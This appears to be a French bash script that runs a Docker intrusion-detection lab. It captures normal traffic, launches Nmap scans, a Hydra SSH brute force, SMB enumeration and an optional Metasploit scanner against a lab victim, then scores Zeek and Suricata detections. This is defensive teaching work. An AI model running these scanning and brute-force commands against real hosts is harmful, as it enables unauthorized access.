#!/usr/bin/env bash
# =============================================================================
# TP6 - Orchestrateur du labo Docker : build -> baseline -> attaques -> analyse
# -----------------------------------------------------------------------------
# À lancer depuis le dossier docker/ sur un hôte Docker (Linux ou Docker Desktop).
#   bash run_lab.sh            # tout le déroulé
#   bash run_lab.sh up         # construire et démarrer seulement
#   bash run_lab.sh baseline   # capturer le trafic normal
#   bash run_lab.sh attack     # lancer et capturer les attaques
#   bash run_lab.sh analyze    # Zeek + Suricata + détecteurs sur les pcap
#   bash run_lab.sh down       # tout arrêter et nettoyer
# =============================================================================
set -uo pipefail
cd "$(dirname "$0")"

DC="docker compose"
ATTACKER="172.30.0.10"
VICTIM="172.30.0.20"
BASE_T="${BASE_T:-45}"      # durée baseline (s)  - mettre 900 pour 15 min
EXEC="$DC exec -T"

banner(){ echo; echo "============================================================"; \
          echo " $1"; echo "============================================================"; }

cap_start(){ # $1 = nom du pcap
  $DC exec -d monitor sh -c "tcpdump -i eth0 -U -w /capture/$1 2>/dev/null"
  sleep 2; }
cap_stop(){ $EXEC monitor pkill -INT tcpdump 2>/dev/null || true; sleep 2; }

check_daemon(){
  if ! docker info >/dev/null 2>&1; then
    echo "[!] Le moteur Docker n'est pas joignable."
    echo "    Démarrez Docker Desktop (ou 'sudo systemctl start docker' sous Linux)"
    echo "    puis relancez. Vérifiez avec :  docker info"
    exit 1
  fi
}

up(){
  check_daemon
  banner "BUILD + UP (réseau isolé tp6net)"
  $DC up -d --build victim attacker monitor
  echo "[*] Attente du démarrage des services victime..."
  sleep 8
  $EXEC attacker sh -c "ping -c1 $VICTIM >/dev/null && echo '[+] victime joignable'"
}

baseline(){
  banner "ÉTAPE 1 - BASELINE (${BASE_T}s de trafic normal)"
  cap_start baseline.pcap
  echo "[*] Génération de trafic normal depuis l'attaquant..."
  $EXEC attacker sh -c "
    for i in \$(seq 1 20); do curl -s http://$VICTIM/ >/dev/null; sleep 0.3; done
    ping -c 10 $VICTIM >/dev/null
    sshpass -p password ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 \
        user@$VICTIM 'uptime; ls; exit' 2>/dev/null || true
    smbclient -L //$VICTIM -N 2>/dev/null | head || true
  "
  sleep "$BASE_T"
  cap_stop
  echo "[+] Baseline capturée -> capture/baseline.pcap"
}

attack(){
  banner "ÉTAPE 2 - ATTAQUES (Nmap + Hydra + SMB) "
  cap_start attack.pcap
  echo "[*] 2.1 Nmap SYN scan..."
  $EXEC attacker nmap -sS -T4 -p 1-1024 "$VICTIM" | tail -15
  echo "[*] 2.2 Hydra brute-force SSH..."
  $EXEC attacker hydra -L wordlists/users.txt -P wordlists/passwords.txt \
        -t 4 -f ssh://"$VICTIM" 2>/dev/null | grep -E "login:|host:" || true
  echo "[*] 2.3 Tentative d'exploit / recon SMB (IPC\$)..."
  $EXEC attacker sh -c "smbclient -L //$VICTIM -N 2>/dev/null | head; \
        nmap -p445 --script smb-protocols,smb-enum-shares $VICTIM 2>/dev/null | tail -12"
  # Option Metasploit (si profil full démarré) :
  if docker ps --format '{{.Names}}' | grep -q tp6-msf; then
    echo "[*] 2.3b Metasploit (conteneur msf)..."
    $EXEC msf sh -c "msfconsole -q -x 'use auxiliary/scanner/smb/smb_version; \
        set RHOSTS $VICTIM; run; exit'" 2>/dev/null | tail -8 || true
  fi
  sleep 3
  cap_stop
  echo "[+] Attaques capturées -> capture/attack.pcap"
}

analyze(){
  check_daemon
  banner "ÉTAPES 3-5 - Zeek + Suricata + détecteurs"
  $EXEC monitor bash docker/process_capture.sh baseline.pcap baseline normal
  $EXEC monitor bash docker/process_capture.sh attack.pcap   attack   attack
  banner "PRECISION / RECALL (données réelles auto-étiquetées)"
  $EXEC monitor bash -c "
    python3 scripts/08_label_from_capture.py /capture/out/baseline/zeek/conn.log \
            /capture/out/attack/zeek/conn.log $ATTACKER \
            /capture/out/ground_truth.csv /capture/out/merged_conn.log
    python3 scripts/06_compute_precision_recall.py /capture/out/merged_conn.log /capture/out/ground_truth.csv
  "
  echo "[+] Résultats dans docker/capture/out/"
}

down(){ banner "ARRÊT + NETTOYAGE"; $DC --profile full down -v; }

case "${1:-all}" in
  up) up;;
  baseline) check_daemon; baseline;;
  attack) check_daemon; attack;;
  analyze) analyze;;
  down) down;;
  all) up; baseline; attack; analyze;
       echo; echo "[✓] Terminé. 'bash run_lab.sh down' pour nettoyer.";;
  *) echo "usage: run_lab.sh {all|up|baseline|attack|analyze|down}";;
esac
